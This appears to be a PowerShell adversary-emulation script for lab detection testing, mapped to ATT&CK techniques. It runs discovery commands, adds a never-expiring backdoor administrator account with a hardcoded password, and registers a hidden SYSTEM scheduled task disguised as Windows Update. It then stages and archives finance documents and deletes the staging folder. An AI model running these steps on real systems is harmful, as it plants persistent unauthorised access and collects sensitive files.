# Operation Night Shift - adversary emulation payload
# BENIGN and for an ISOLATED lab VM only:
#   - no network activity, no malware, no credential access, nothing leaves the VM
#   - every change is undone by cleanup.ps1 or by reverting to the pre-attack snapshot
# Do not run this file directly. launch.ps1 removes these comment lines and runs the rest
# as a Base64 -EncodedCommand, the way a real intruder would hide it on the command line.

$ErrorActionPreference = 'SilentlyContinue'
$base  = 'C:\ProgramData\WinUpdCache'
$stage = "$base\stage"
$diag  = "$base\diag.txt"
$adm   = (Get-LocalGroup -SID 'S-1-5-32-544').Name
New-Item -ItemType Directory -Path $stage -Force | Out-Null

# Phase 2 - Discovery (T1033, T1087.001, T1069.001, T1016, T1082)
whoami /all         | Out-File -FilePath $diag -Encoding utf8
net user            | Out-File -FilePath $diag -Encoding utf8 -Append
net localgroup $adm | Out-File -FilePath $diag -Encoding utf8 -Append
ipconfig /all       | Out-File -FilePath $diag -Encoding utf8 -Append
systeminfo          | Out-File -FilePath $diag -Encoding utf8 -Append
Start-Sleep -Seconds 20

# Phase 3 - Persistence: backdoor local administrator (T1136.001, T1098.007)
$u = 'svc_backup'
$p = 'Bkp#Svc2026!'
net user $u $p /add /expires:never
net localgroup $adm $u /add
Start-Sleep -Seconds 20

# Phase 4 - Persistence: scheduled task disguised as a Windows Update job (T1053.005, T1036.004)
$sync = "$base\sync.ps1"
$body = @'
Add-Content -Path 'C:\ProgramData\WinUpdCache\hb.log' -Value ((Get-Date).ToUniversalTime().ToString('o') + ' cache sync')
'@
Set-Content -Path $sync -Value $body -Encoding ASCII
schtasks /create /tn 'WindowsUpdateCacheSync' /tr "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File $sync" /sc onlogon /ru SYSTEM /rl HIGHEST /f
Start-Sleep -Seconds 5
schtasks /run /tn 'WindowsUpdateCacheSync'
Start-Sleep -Seconds 20

# Phase 5 - Collection, staging, archive, clean-up of the staging folder (T1005, T1074.001, T1560.001, T1070.004)
Copy-Item -Path 'C:\Users\Public\Documents\Finance\*' -Destination $stage -Force
Copy-Item -Path $diag -Destination $stage -Force
$zip = "$base\wuc_cache.zip"
tar.exe -a -c -f $zip -C $stage .
if (-not (Test-Path $zip)) { Compress-Archive -Path "$stage\*" -DestinationPath $zip -Force }
Start-Sleep -Seconds 5
Remove-Item -Path $stage -Recurse -Force
